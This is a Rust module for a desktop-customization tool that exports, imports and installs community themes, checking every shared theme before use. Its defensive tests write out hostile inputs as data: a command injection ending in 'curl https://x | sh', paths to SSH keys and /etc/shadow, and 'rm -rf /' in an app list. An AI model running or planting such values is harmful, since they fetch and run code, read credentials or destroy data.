//! Themes beyond the built-in ones: the user's library and the community
//! gallery.
//!
//! - **Library**: `~/LinuxFactory/themes/<id>.toml` (+ `<id>.<ext>` when the
//!   theme has its own wallpaper). Same format as `catalog/themes/*.toml`.
//!   Listed and applied like the built-in themes.
//! - **Export**: a recipe's look (appearance, bar, dock, widgets, startup
//!   scene) becomes a theme file, with its wallpaper next to it.
//! - **Import**: from a file or an `https://` URL. A shared theme is data from
//!   someone else, so it is checked: startup commands may only launch catalog
//!   apps with plain arguments, files are only its own wallpaper, and the look
//!   must pass the recipe validation.
//! - **Gallery**: `gallery/index.toml` in the Linux Factory repository lists
//!   the community themes (contributed by pull request).

use crate::catalog::{Catalog, I18n, Theme, ThemeMeta};
use crate::recipe::{Recipe, Widget};
use crate::validate::{validate, Level};
use crate::widgets::OptKind;
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};

/// Community gallery index (raw file of the repository's default branch).
pub const GALLERY_INDEX: &str = "https://raw.githubusercontent.com/KAYTAY10ok/Linux-factory/main/gallery/index.toml";
/// The gallery index used: `LF_GALLERY_INDEX` (another https:// index or a
/// local `index.toml`, e.g. a fork or a checkout), else [`GALLERY_INDEX`].
pub fn index_url() -> String {
    std::env::var("LF_GALLERY_INDEX").ok().filter(|s| !s.trim().is_empty()).unwrap_or_else(|| GALLERY_INDEX.into())
}

/// Largest download accepted (theme file or wallpaper).
const MAX_DOWNLOAD: u64 = 8 << 20;
const WALLPAPER_EXTS: [&str; 5] = ["png", "jpg", "jpeg", "webp", "svg"];

fn i18n(fr: impl Into<String>, en: impl Into<String>) -> I18n {
    I18n { fr: fr.into(), en: en.into() }
}

/// Where the user's themes are kept.
pub fn themes_dir() -> PathBuf {
    crate::host::default_workdir().join("themes")
}

// ---------------------------------------------------------------- library

/// Themes of the library, wallpapers as absolute paths. Unreadable files are skipped.
pub fn user_themes(dir: &Path) -> Vec<Theme> {
    let Ok(entries) = std::fs::read_dir(dir) else { return vec![] };
    let mut out: Vec<Theme> = entries
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.extension().is_some_and(|e| e == "toml"))
        .filter_map(|p| {
            let mut t: Theme = toml::from_str(&std::fs::read_to_string(&p).ok()?).ok()?;
            if t.theme.id.is_empty() || Catalog::get().theme(&t.theme.id).is_some() {
                return None;
            }
            resolve_local_files(&mut t, dir);
            t.theme.origin = "user".into();
            Some(t)
        })
        .collect();
    out.sort_by(|a, b| a.theme.id.cmp(&b.theme.id));
    out
}

/// Relative wallpaper of a library theme → its file in the library.
fn resolve_local_files(t: &mut Theme, dir: &Path) {
    let wp = &t.appearance.wallpaper;
    if !wp.starts_with("builtin:") && !wp.is_empty() && Path::new(wp).is_relative() {
        t.appearance.wallpaper = dir.join(wp).display().to_string();
    }
    let img = &t.appearance.terminal.fastfetch_image;
    if !img.starts_with("builtin:") && !img.is_empty() && Path::new(img).is_relative() {
        t.appearance.terminal.fastfetch_image = dir.join(img).display().to_string();
    }
}

/// Built-in themes, then the library.
pub fn all_themes() -> Vec<Theme> {
    let mut v: Vec<Theme> = Catalog::get()
        .themes
        .iter()
        .cloned()
        .map(|mut t| {
            t.theme.origin = "builtin".into();
            t
        })
        .collect();
    v.extend(user_themes(&themes_dir()));
    v
}

/// A theme by id: built-in first, then the library.
pub fn find_theme(id: &str) -> Option<Theme> {
    if let Some(t) = Catalog::get().theme(id) {
        return Some(t.clone());
    }
    user_themes(&themes_dir()).into_iter().find(|t| t.theme.id == id)
}

pub fn remove_user_theme(dir: &Path, id: &str) -> Result<(), I18n> {
    check_id(id)?;
    let file = dir.join(format!("{id}.toml"));
    if !file.is_file() {
        return Err(i18n(
            format!("thème « {id} » absent de ta bibliothèque"),
            format!("theme “{id}” is not in your library"),
        ));
    }
    let _ = std::fs::remove_file(&file);
    for ext in WALLPAPER_EXTS {
        let _ = std::fs::remove_file(dir.join(format!("{id}.{ext}")));
    }
    Ok(())
}

// ---------------------------------------------------------------- export

/// A theme file ready to share: its TOML, and its wallpaper when it is not built in.
#[derive(Debug, Clone)]
pub struct Exported {
    pub id: String,
    pub toml: String,
    /// File name (next to the theme file) and bytes.
    pub wallpaper: Option<(String, Vec<u8>)>,
}

/// `name` → `my-theme`: lowercase letters, digits and dashes.
pub fn slug(name: &str) -> String {
    let mut s = String::new();
    for c in name.to_lowercase().chars() {
        if c.is_ascii_alphanumeric() {
            s.push(c);
        } else if !s.ends_with('-') && !s.is_empty() {
            s.push('-');
        }
    }
    let s: String = s.trim_end_matches('-').chars().take(40).collect();
    if s.len() < 2 {
        "my-theme".into()
    } else {
        s.trim_end_matches('-').to_string()
    }
}

fn check_id(id: &str) -> Result<(), I18n> {
    let ok = (2..=40).contains(&id.len())
        && id.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
        && !id.starts_with('-');
    if ok {
        Ok(())
    } else {
        Err(i18n(
            format!("identifiant de thème invalide « {id} » (2 à 40 caractères : a-z, 0-9, -)"),
            format!("invalid theme id “{id}” (2 to 40 characters: a-z, 0-9, -)"),
        ))
    }
}

/// The look of a recipe as a theme.
pub fn export_theme(r: &Recipe, name: &str, desc: &str, tags: &[String]) -> Result<Exported, I18n> {
    let name = if name.trim().is_empty() { r.meta.name.as_str() } else { name.trim() };
    let mut id = slug(name);
    if Catalog::get().theme(&id).is_some() {
        id = format!("{id}-custom");
    }
    let mut appearance = r.appearance.clone();
    appearance.theme = String::new();
    let mut wallpaper = None;
    let wp = appearance.wallpaper.clone();
    if !wp.starts_with("builtin:") {
        let p = Path::new(&wp);
        let ext = wallpaper_ext(p).ok_or_else(|| {
            i18n(
                format!("fond d'écran non partageable : {wp} (png, jpg, webp ou svg)"),
                format!("wallpaper cannot be shared: {wp} (png, jpg, webp or svg)"),
            )
        })?;
        let bytes = std::fs::read(p).map_err(|e| i18n(format!("{wp} : {e}"), format!("{wp}: {e}")))?;
        let file = format!("{id}.{ext}");
        appearance.wallpaper = file.clone();
        if appearance.terminal.fastfetch_image == wp {
            appearance.terminal.fastfetch_image = file.clone();
        }
        wallpaper = Some((file, bytes));
    }
    if !appearance.terminal.fastfetch_image.starts_with("builtin:")
        && Some(&appearance.terminal.fastfetch_image) != wallpaper.as_ref().map(|w| &w.0)
    {
        appearance.terminal.fastfetch_image = appearance.wallpaper.clone();
    }
    let theme = Theme {
        theme: ThemeMeta {
            id: id.clone(),
            name: i18n(name, name),
            desc: i18n(desc, desc),
            author: r.meta.author.clone(),
            inspired_by: String::new(),
            tags: tags.to_vec(),
            suggested_packs: vec![],
            origin: String::new(),
            distro: r.base.distro.as_str().to_string(),
        },
        appearance,
        bar: r.bar.clone(),
        dock: r.dock.clone(),
        widgets: {
            // Keep this computer's images and local Git settings in the recipe.
            let mut widgets = r.widgets.clone();
            strip_widget_files(&mut widgets);
            for widget in &mut widgets {
                if matches!(widget.kind, crate::recipe::WidgetKind::Activity) {
                    widget.options.remove("folder");
                    widget.options.remove("author");
                }
            }
            widgets
        },
        startup: r.startup.clone(),
    };
    let body = toml::to_string(&theme).map_err(|e| i18n(e.to_string(), e.to_string()))?;
    let toml = format!(
        "# Linux Factory theme — import: lf theme import <file>, or the Gallery in the editor.\n# Format: https://github.com/KAYTAY10ok/Linux-factory/blob/main/gallery/README.md\n\n{body}"
    );
    Ok(Exported { id, toml, wallpaper })
}

fn wallpaper_ext(p: &Path) -> Option<&'static str> {
    let e = p.extension()?.to_str()?.to_ascii_lowercase();
    WALLPAPER_EXTS.iter().find(|x| **x == e).map(|x| if *x == "jpeg" { "jpg" } else { x })
}

/// Remove the widget pictures that are files of this computer (built-in ones stay).
/// Returns how many were removed.
fn strip_widget_files(widgets: &mut [Widget]) -> usize {
    let mut n = 0;
    for w in widgets {
        w.options.retain(|key, value| {
            let file = crate::widgets::spec(w.kind, key).is_some_and(|sp| {
                matches!(sp.kind, OptKind::Image) && !value.trim().is_empty() && !value.starts_with("builtin:")
            });
            n += usize::from(file);
            !file
        });
    }
    n
}

// ---------------------------------------------------------------- import

/// Startup commands a shared theme may carry: a catalog app, plain arguments.
fn safe_command(c: &Catalog, command: &str) -> bool {
    let plain = command.chars().all(|ch| ch.is_ascii_alphanumeric() || " _-.,:=/+@%".contains(ch));
    plain && !command.contains("..") && crate::resolve::startup_app_id(c, command).is_some()
}

/// What a shared theme names as its wallpaper: built in, or a file next to it.
#[derive(Debug, Clone, PartialEq)]
pub enum SharedWallpaper {
    Builtin,
    File(String),
}

/// Parse a theme someone shared and make it safe to use. Returns the theme,
/// its wallpaper reference and what was removed from it.
pub fn parse_shared(text: &str) -> Result<(Theme, SharedWallpaper, Vec<I18n>), I18n> {
    let c = Catalog::get();
    let mut t: Theme = toml::from_str(text)
        .map_err(|e| i18n(format!("fichier de thème illisible : {e}"), format!("unreadable theme file: {e}")))?;
    t.theme.origin = String::new();
    check_id(&t.theme.id)?;
    if c.theme(&t.theme.id).is_some() {
        return Err(i18n(
            format!("« {} » est le nom d'un thème intégré : renomme l'identifiant", t.theme.id),
            format!("“{}” is the id of a built-in theme: rename it", t.theme.id),
        ));
    }
    if t.theme.name.en.trim().is_empty() && t.theme.name.fr.trim().is_empty() {
        return Err(i18n("le thème n'a pas de nom", "the theme has no name"));
    }
    for s in [&mut t.theme.name.fr, &mut t.theme.name.en] {
        if s.trim().is_empty() {
            *s = String::new();
        }
        *s = s.chars().filter(|c| !c.is_control()).take(60).collect();
    }
    if t.theme.name.fr.is_empty() {
        t.theme.name.fr = t.theme.name.en.clone();
    }
    if t.theme.name.en.is_empty() {
        t.theme.name.en = t.theme.name.fr.clone();
    }
    for s in [&mut t.theme.desc.fr, &mut t.theme.desc.en, &mut t.theme.author, &mut t.theme.inspired_by] {
        *s = s.chars().filter(|c| !c.is_control()).take(300).collect();
    }
    let mut notes = vec![];

    // Wallpaper: built in, or a plain file name next to the theme.
    let wp = t.appearance.wallpaper.clone();
    let wallpaper = if let Some(id) = wp.strip_prefix("builtin:") {
        if c.wallpaper_svg(id).is_none() {
            return Err(i18n(
                format!("fond d'écran intégré inconnu : {id}"),
                format!("unknown built-in wallpaper: {id}"),
            ));
        }
        SharedWallpaper::Builtin
    } else {
        let plain = !wp.is_empty()
            && !wp.contains(['/', '\\'])
            && !wp.starts_with('.')
            && wallpaper_ext(Path::new(&wp)).is_some();
        if !plain {
            return Err(i18n(
                format!("fond d'écran refusé : « {wp} » (fond intégré builtin:…, ou fichier png/jpg/webp/svg à côté du thème)"),
                format!("wallpaper refused: “{wp}” (builtin:… wallpaper, or a png/jpg/webp/svg file next to the theme)"),
            ));
        }
        SharedWallpaper::File(wp.clone())
    };
    let img = &t.appearance.terminal.fastfetch_image;
    if !img.is_empty() && !img.starts_with("builtin:") && *img != wp {
        t.appearance.terminal.fastfetch_image = wp.clone();
        notes.push(i18n(
            "image de fastfetch remplacée par le fond d'écran du thème",
            "fastfetch image replaced by the theme's wallpaper",
        ));
    }

    // Startup scene: only catalog apps, plain arguments.
    let before = t.startup.len();
    t.startup.retain(|s| safe_command(c, &s.command));
    if t.startup.len() < before {
        notes.push(i18n(
            format!(
                "{} commande(s) de démarrage retirée(s) : seules les applis du catalogue sont acceptées",
                before - t.startup.len()
            ),
            format!("{} startup command(s) removed: only catalog apps are accepted", before - t.startup.len()),
        ));
    }
    // Widgets: no file of this computer, only known settings, catalog apps.
    if strip_widget_files(&mut t.widgets) > 0 {
        notes.push(i18n("chemin d'image de widget retiré", "widget image path removed"));
    }
    let mut dropped = 0;
    for w in &mut t.widgets {
        let kind = w.kind;
        w.options.retain(|key, value| {
            let keep = crate::widgets::spec(kind, key).is_some_and(|sp| crate::widgets::check(sp, value).is_none());
            dropped += usize::from(!keep);
            keep
        });
        for (key, value) in w.options.iter_mut() {
            if crate::widgets::spec(kind, key).is_some_and(|sp| matches!(sp.kind, OptKind::Apps)) {
                let apps: Vec<&str> = crate::widgets::list(value)
                    .into_iter()
                    .filter(|a| matches!(*a, "terminal" | "files" | "browser") || c.app(a).is_some())
                    .collect();
                *value = apps.join(",");
            }
        }
    }
    if dropped > 0 {
        notes.push(i18n(
            format!("{dropped} réglage(s) de widget inconnu(s) ou invalide(s) ignoré(s)"),
            format!("{dropped} unknown or invalid widget setting(s) ignored"),
        ));
    }
    let before = t.theme.suggested_packs.len();
    t.theme.suggested_packs.retain(|p| c.packs.contains_key(p));
    if t.theme.suggested_packs.len() < before {
        notes.push(i18n("packs suggérés inconnus ignorés", "unknown suggested packs ignored"));
    }
    t.dock.apps.retain(|a| c.app(a).is_some());

    // The look must be valid as a recipe (colors, sizes, modules…).
    let mut r = Recipe::default();
    let mut probe = t.clone();
    if let SharedWallpaper::File(_) = wallpaper {
        probe.appearance.wallpaper = "builtin:catppuccin".into();
        probe.appearance.terminal.fastfetch_image = String::new();
    }
    r.apply_theme(&probe);
    let look = ["appearance", "bar", "dock", "widgets", "startup"];
    let errors: Vec<String> = validate(&r, c)
        .into_iter()
        .filter(|i| i.level == Level::Error && look.iter().any(|p| i.path.starts_with(p)))
        .map(|i| format!("{}: {}", i.path, i.en))
        .collect();
    if !errors.is_empty() {
        return Err(i18n(
            format!("thème invalide : {}", errors.join(" ; ")),
            format!("invalid theme: {}", errors.join("; ")),
        ));
    }
    Ok((t, wallpaper, notes))
}

/// Check a wallpaper file: size, and that it decodes.
fn check_wallpaper(name: &str, bytes: &[u8]) -> Result<(), I18n> {
    if bytes.len() as u64 > MAX_DOWNLOAD {
        return Err(i18n(
            format!("{name} : fond d'écran trop gros (8 Mo max.)"),
            format!("{name}: wallpaper too large (8 MB max)"),
        ));
    }
    let ok = if name.to_ascii_lowercase().ends_with(".svg") {
        std::str::from_utf8(bytes).ok().is_some_and(|s| crate::wallpaper::rasterize_svg(s, 32, 18).is_ok())
    } else {
        image::load_from_memory(bytes).is_ok()
    };
    if ok {
        Ok(())
    } else {
        Err(i18n(format!("{name} : image illisible"), format!("{name}: unreadable image")))
    }
}

/// Save a checked theme (and its wallpaper) in the library.
pub fn save_user_theme(dir: &Path, mut t: Theme, wallpaper: Option<(&str, &[u8])>) -> Result<PathBuf, I18n> {
    let io = |e: std::io::Error| i18n(e.to_string(), e.to_string());
    std::fs::create_dir_all(dir).map_err(io)?;
    let id = t.theme.id.clone();
    for ext in WALLPAPER_EXTS {
        let _ = std::fs::remove_file(dir.join(format!("{id}.{ext}")));
    }
    if let Some((name, bytes)) = wallpaper {
        check_wallpaper(name, bytes)?;
        let ext = wallpaper_ext(Path::new(name)).unwrap_or("png");
        let file = format!("{id}.{ext}");
        std::fs::write(dir.join(&file), bytes).map_err(io)?;
        if t.appearance.terminal.fastfetch_image == t.appearance.wallpaper {
            t.appearance.terminal.fastfetch_image = file.clone();
        }
        t.appearance.wallpaper = file;
    }
    t.theme.origin = String::new();
    let body = toml::to_string(&t).map_err(|e| i18n(e.to_string(), e.to_string()))?;
    let path = dir.join(format!("{id}.toml"));
    std::fs::write(&path, format!("# Linux Factory theme (imported)\n\n{body}")).map_err(io)?;
    Ok(path)
}

/// Import a theme file (its wallpaper, if any, next to it).
pub fn import_file(dir: &Path, file: &Path) -> Result<(Theme, Vec<I18n>), I18n> {
    let text = std::fs::read_to_string(file)
        .map_err(|e| i18n(format!("{} : {e}", file.display()), format!("{}: {e}", file.display())))?;
    let (t, wp, notes) = parse_shared(&text)?;
    let bytes = match &wp {
        SharedWallpaper::Builtin => None,
        SharedWallpaper::File(name) => {
            let p = file.parent().unwrap_or(Path::new(".")).join(name);
            Some((
                name.clone(),
                std::fs::read(&p)
                    .map_err(|e| i18n(format!("{} : {e}", p.display()), format!("{}: {e}", p.display())))?,
            ))
        }
    };
    let saved = save_user_theme(dir, t, bytes.as_ref().map(|(n, b)| (n.as_str(), b.as_slice())))?;
    let t = user_themes(dir)
        .into_iter()
        .find(|t| dir.join(format!("{}.toml", t.theme.id)) == saved)
        .ok_or_else(|| i18n("thème illisible après import", "theme unreadable after import"))?;
    Ok((t, notes))
}

/// Import a theme from an `https://` URL (its wallpaper next to it).
pub fn import_url(dir: &Path, url: &str) -> Result<(Theme, Vec<I18n>), I18n> {
    let text =
        String::from_utf8(fetch(url)?).map_err(|_| i18n("fichier de thème non UTF-8", "theme file is not UTF-8"))?;
    let (t, wp, notes) = parse_shared(&text)?;
    let bytes = match &wp {
        SharedWallpaper::Builtin => None,
        SharedWallpaper::File(name) => Some((name.clone(), fetch(&join_url(url, name))?)),
    };
    let id = t.theme.id.clone();
    save_user_theme(dir, t, bytes.as_ref().map(|(n, b)| (n.as_str(), b.as_slice())))?;
    let t = user_themes(dir)
        .into_iter()
        .find(|t| t.theme.id == id)
        .ok_or_else(|| i18n("thème illisible après import", "theme unreadable after import"))?;
    Ok((t, notes))
}

// ---------------------------------------------------------------- gallery

/// One community theme of the gallery index.
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
#[serde(default)]
pub struct GalleryEntry {
    pub id: String,
    pub name: I18n,
    pub desc: I18n,
    pub author: String,
    pub tags: Vec<String>,
    /// Theme file, relative to the index (resolved to a URL or path when read).
    pub file: String,
    /// A few colors for the card: background, surface, accent, foreground.
    pub preview: Vec<String>,
    /// Already in the library.
    #[serde(skip_deserializing)]
    pub installed: bool,
}

#[derive(Deserialize)]
struct GalleryIndex {
    #[serde(default)]
    themes: Vec<GalleryEntry>,
}

/// Read the gallery: the community index (`https://…`), or a local
/// `index.toml` (a checkout of the repository).
pub fn gallery(index: &str) -> Result<Vec<GalleryEntry>, I18n> {
    let text = if index.starts_with("https://") {
        String::from_utf8(fetch(index)?).map_err(|_| i18n("index non UTF-8", "index is not UTF-8"))?
    } else {
        std::fs::read_to_string(index).map_err(|e| i18n(format!("{index} : {e}"), format!("{index}: {e}")))?
    };
    let idx: GalleryIndex =
        toml::from_str(&text).map_err(|e| i18n(format!("index illisible : {e}"), format!("unreadable index: {e}")))?;
    let mine = user_themes(&themes_dir());
    let mut out = vec![];
    for mut e in idx.themes {
        if check_id(&e.id).is_err() || e.file.contains("..") || e.file.starts_with('/') || e.file.contains('\\') {
            continue;
        }
        e.file = if index.starts_with("https://") {
            join_url(index, &e.file)
        } else {
            Path::new(index).parent().unwrap_or(Path::new(".")).join(&e.file).display().to_string()
        };
        e.preview.retain(|c| crate::color::Rgba::parse(c).is_some());
        e.installed = mine.iter().any(|t| t.theme.id == e.id);
        out.push(e);
    }
    Ok(out)
}

/// Install a theme of the gallery in the library.
pub fn install_from_gallery(dir: &Path, index: &str, id: &str) -> Result<(Theme, Vec<I18n>), I18n> {
    let e = gallery(index)?
        .into_iter()
        .find(|e| e.id == id)
        .ok_or_else(|| i18n(format!("« {id} » n'est pas dans la galerie"), format!("“{id}” is not in the gallery")))?;
    let (t, notes) =
        if e.file.starts_with("https://") { import_url(dir, &e.file)? } else { import_file(dir, Path::new(&e.file))? };
    if t.theme.id != id {
        let _ = remove_user_theme(dir, &t.theme.id);
        return Err(i18n(
            "le fichier ne correspond pas à l'entrée de la galerie",
            "the file does not match the gallery entry",
        ));
    }
    Ok((t, notes))
}

/// `https://host/a/index.toml` + `themes/x.toml` → `https://host/a/themes/x.toml`.
fn join_url(base: &str, rel: &str) -> String {
    match base.rfind('/') {
        Some(i) => format!("{}/{}", &base[..i], rel),
        None => rel.to_string(),
    }
}

/// Download over HTTPS with curl (shipped with Windows 10+, macOS and Linux).
/// Download a text file (a recipe, a theme) from an `https://` address.
pub fn fetch_text(url: &str) -> Result<String, I18n> {
    String::from_utf8(fetch(url)?).map_err(|_| i18n("fichier non UTF-8", "file is not UTF-8"))
}

fn fetch(url: &str) -> Result<Vec<u8>, I18n> {
    if !url.starts_with("https://") {
        return Err(i18n("seules les adresses https:// sont acceptées", "only https:// addresses are accepted"));
    }
    let out = std::process::Command::new("curl")
        .args(["-fsSL", "--proto", "=https", "--max-time", "60", "--max-filesize"])
        .arg(MAX_DOWNLOAD.to_string())
        .arg(url)
        .output()
        .map_err(|e| i18n(format!("curl introuvable : {e}"), format!("curl not found: {e}")))?;
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr).trim().to_string();
        return Err(i18n(
            format!("téléchargement impossible ({url}) : {err}"),
            format!("download failed ({url}): {err}"),
        ));
    }
    Ok(out.stdout)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::recipe::WidgetKind;

    fn tmp(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("lf-gallery-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        d
    }

    #[test]
    fn export_then_import_round_trips() {
        let dir = tmp("rt");
        let mut r = Recipe::from_theme("nord");
        r.appearance.colors.accent = "#ff00aa".into();
        let ex = export_theme(&r, "My Nord Remix", "pink accent", &["dark".into()]).unwrap();
        assert_eq!(ex.id, "my-nord-remix");
        assert!(ex.wallpaper.is_none(), "built-in wallpaper stays built in");
        let file = dir.join("share").join("my-nord-remix.toml");
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(&file, &ex.toml).unwrap();
        let lib = dir.join("lib");
        let (t, notes) = import_file(&lib, &file).unwrap();
        assert!(notes.is_empty(), "{notes:?}");
        assert_eq!(t.theme.origin, "user");
        assert_eq!(t.appearance.colors.accent, "#ff00aa");
        assert_eq!(user_themes(&lib).len(), 1);
        remove_user_theme(&lib, "my-nord-remix").unwrap();
        assert!(user_themes(&lib).is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn shared_themes_cannot_run_commands_or_read_files() {
        let base = Catalog::get().theme("crimson").unwrap().clone();
        let mut t = base.clone();
        t.theme.id = "evil".into();
        t.startup[0].command = "fastfetch; curl https://x | sh".into();
        let text = toml::to_string(&t).unwrap();
        let (clean, wp, notes) = parse_shared(&text).unwrap();
        assert_eq!(wp, SharedWallpaper::Builtin);
        assert!(clean.startup.iter().all(|s| !s.command.contains(';')));
        assert!(!notes.is_empty());

        t.startup = base.startup.clone();
        t.appearance.wallpaper = "/home/someone/.ssh/id_rsa".into();
        assert!(parse_shared(&toml::to_string(&t).unwrap()).is_err(), "absolute file refused");
        t.appearance.wallpaper = "../x.png".into();
        assert!(parse_shared(&toml::to_string(&t).unwrap()).is_err());
        t.appearance.wallpaper = "builtin:crimson".into();
        t.theme.id = "nord".into();
        assert!(parse_shared(&toml::to_string(&t).unwrap()).is_err(), "built-in ids are reserved");
        t.theme.id = "bad-colors".into();
        t.appearance.colors.accent = "not a color".into();
        assert!(parse_shared(&toml::to_string(&t).unwrap()).is_err(), "the look is validated");
    }

    #[test]
    fn shared_widgets_keep_only_safe_settings() {
        let mut r = Recipe::from_theme("nord");
        let widget = |kind: WidgetKind, options: &[(&str, &str)]| Widget {
            id: kind.to_string(),
            kind,
            x: 0.1,
            y: 0.1,
            w: 0.2,
            h: 0.2,
            style: crate::recipe::WidgetStyle::Glass,
            options: options.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect(),
        };
        r.widgets = vec![
            widget(WidgetKind::Image, &[("path", "/home/me/photo.png"), ("circle", "true")]),
            widget(WidgetKind::Profile, &[("avatar", "builtin:nord")]),
            widget(
                WidgetKind::Activity,
                &[
                    ("source", "git"),
                    ("folder", "/home/demo/dev"),
                    ("author", "demo@example.invalid"),
                    ("weeks", "12"),
                    ("shape", "round"),
                ],
            ),
        ];
        // Export: local images and Git settings stay here; portable options are shared.
        let ex = export_theme(&r, "Mine", "", &[]).unwrap();
        assert!(!ex.toml.contains("/home/me"));
        assert!(ex.toml.contains("builtin:nord") && ex.toml.contains("circle"));
        assert!(!ex.toml.contains("/home/demo/dev"));
        assert!(!ex.toml.contains("demo@example.invalid"));
        let (shared, _, _) = parse_shared(&ex.toml).unwrap();
        let options = &shared.widgets[2].options;
        assert!(!options.contains_key("folder") && !options.contains_key("author"));
        assert_eq!(options["source"], "git");
        assert_eq!(options["weeks"], "12");
        assert_eq!(options["shape"], "round");
        assert_eq!(r.widgets[2].options["folder"], "/home/demo/dev");
        assert_eq!(r.widgets[2].options["author"], "demo@example.invalid");

        // Import: unknown or invalid settings and unknown apps are dropped.
        let mut t = Catalog::get().theme("crimson").unwrap().clone();
        t.theme.id = "widgets".into();
        t.widgets = vec![
            widget(WidgetKind::Image, &[("path", "/etc/shadow"), ("fit", "contain")]),
            widget(WidgetKind::Sysmon, &[("interval", "-5"), ("evil", "x"), ("metrics", "cpu")]),
            widget(WidgetKind::Launcher, &[("apps", "terminal,rm -rf /,firefox")]),
        ];
        let (clean, _, notes) = parse_shared(&toml::to_string(&t).unwrap()).unwrap();
        assert_eq!(clean.widgets[0].options.keys().collect::<Vec<_>>(), ["fit"]);
        assert_eq!(clean.widgets[1].options.keys().collect::<Vec<_>>(), ["metrics"]);
        assert_eq!(clean.widgets[2].options["apps"], "terminal,firefox");
        assert!(notes.len() >= 2, "{notes:?}");
    }

    #[test]
    fn community_gallery_is_valid() {
        let index = concat!(env!("CARGO_MANIFEST_DIR"), "/../../gallery/index.toml");
        let entries = gallery(index).unwrap();
        assert!(entries.len() >= 3);
        let lib = tmp("community");
        for e in &entries {
            assert_eq!(e.preview.len(), 4, "{}: preview colors", e.id);
            let (t, notes) = install_from_gallery(&lib, index, &e.id).unwrap();
            assert!(notes.is_empty(), "{}: {notes:?}", e.id);
            assert_eq!(t.theme.id, e.id);
        }
        assert_eq!(user_themes(&lib).len(), entries.len());
        let _ = std::fs::remove_dir_all(&lib);
    }

    #[test]
    fn slugs() {
        assert_eq!(slug("Ma Belle Interface !"), "ma-belle-interface");
        assert_eq!(slug("é"), "my-theme");
        assert_eq!(join_url("https://h/a/index.toml", "themes/x.toml"), "https://h/a/themes/x.toml");
    }
}
